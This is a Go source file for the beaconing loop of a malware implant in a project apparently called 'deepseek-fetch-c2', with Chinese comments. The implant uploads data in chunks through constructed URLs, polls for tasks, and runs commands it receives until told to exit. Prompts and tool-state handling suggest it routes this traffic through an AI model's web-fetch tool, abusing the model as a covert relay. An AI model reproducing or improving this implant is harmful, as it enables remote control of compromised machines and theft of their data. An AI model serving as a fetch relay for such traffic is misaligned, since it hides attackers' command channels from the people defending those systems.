package main

import (
	"fmt"
	"sync"
	"time"

	"deepseek-fetch-c2/internal/proto"
)

type fetchOut struct {
	text    string
	state   ToolState
	toolErr string
	apiErr  string
}

// cycle 执行一轮：处理待执行任务 -> 并发上传分片/轮询 -> 解析并执行下发任务。
// 返回 false 表示收到 !exit。
func (im *Implant) cycle() bool {
	if im.PendingTask != nil {
		if !im.handleTask(im.PendingTask) {
			return false
		}
	}

	chunks := im.peekChunks(im.Parallel)
	pairs := im.buildURLs(chunks)

	desc := "-"
	if len(chunks) > 0 {
		desc = ""
		for i, c := range chunks {
			if i > 0 {
				desc += ","
			}
			ridTail := c.RID
			if len(ridTail) > 4 {
				ridTail = ridTail[len(ridTail)-4:]
			}
			desc += fmt.Sprintf("%s:%d/%d", ridTail, c.Idx+1, c.Total)
		}
	}
	lens := make([]int, 0, len(pairs))
	for _, p := range pairs {
		lens = append(lens, len(p.URL))
	}
	fmt.Printf("[*] beacon seq=%d cid=%s par=%d [%s] url_len=%v\n",
		im.Seq, im.CID, len(pairs), desc, lens)

	baseAttempt := im.AttemptCtr % len(singlePrompts)
	im.AttemptCtr++

	results := make([]fetchOut, len(pairs))
	var wg sync.WaitGroup
	for i, p := range pairs {
		wg.Add(1)
		go func(i int, urlStr string) {
			defer wg.Done()
			t, st, te, ae := im.fetchRetry(urlStr, baseAttempt)
			results[i] = fetchOut{text: t, state: st, toolErr: te, apiErr: ae}
		}(i, p.URL)
	}
	wg.Wait()

	anyFetch := false
	var gotTask *proto.Task
	for i, p := range pairs {
		out := results[i]
		okFetch, task, errStr := im.parseResponse(out.text, out.state, out.toolErr, out.apiErr, p.Seq)
		if okFetch {
			anyFetch = true
			if p.Chunk != nil {
				im.consumeChunk(p.Chunk.RID, p.Chunk.Idx)
			}
			if errStr != "" {
				fmt.Printf("    ~ %s\n", errStr)
			}
		} else {
			fmt.Printf("    ! beacon 失败(分片将重发): %s\n", errStr)
		}
		if task != nil && gotTask == nil {
			if _, seen := im.History[task.ID]; !seen {
				gotTask = task
			}
		}
	}

	if gotTask != nil {
		fmt.Printf("[*] 收到任务 %s: %s\n", gotTask.ID, gotTask.Cmd)
		im.PendingTask = gotTask
		im.saveState()
		if !im.handleTask(gotTask) {
			return false
		}
	}
	if !anyFetch {
		time.Sleep(800 * time.Millisecond)
	}
	return true
}

func (im *Implant) run() {
	im.BeaconsSinceReg = im.RegisterEvery // 首个 beacon 即注册
	n := 0
	for im.MaxCycles == 0 || n < im.MaxCycles {
		busy := len(im.Queues) > 0 || im.PendingTask != nil
		if !im.cycle() {
			break
		}
		n++
		busy = busy || len(im.Queues) > 0 || im.PendingTask != nil
		if !busy {
			time.Sleep(time.Duration(im.Interval * float64(time.Second)))
		}
	}
	fmt.Printf("[*] implant 退出, 共 %d cycles\n", n)
}
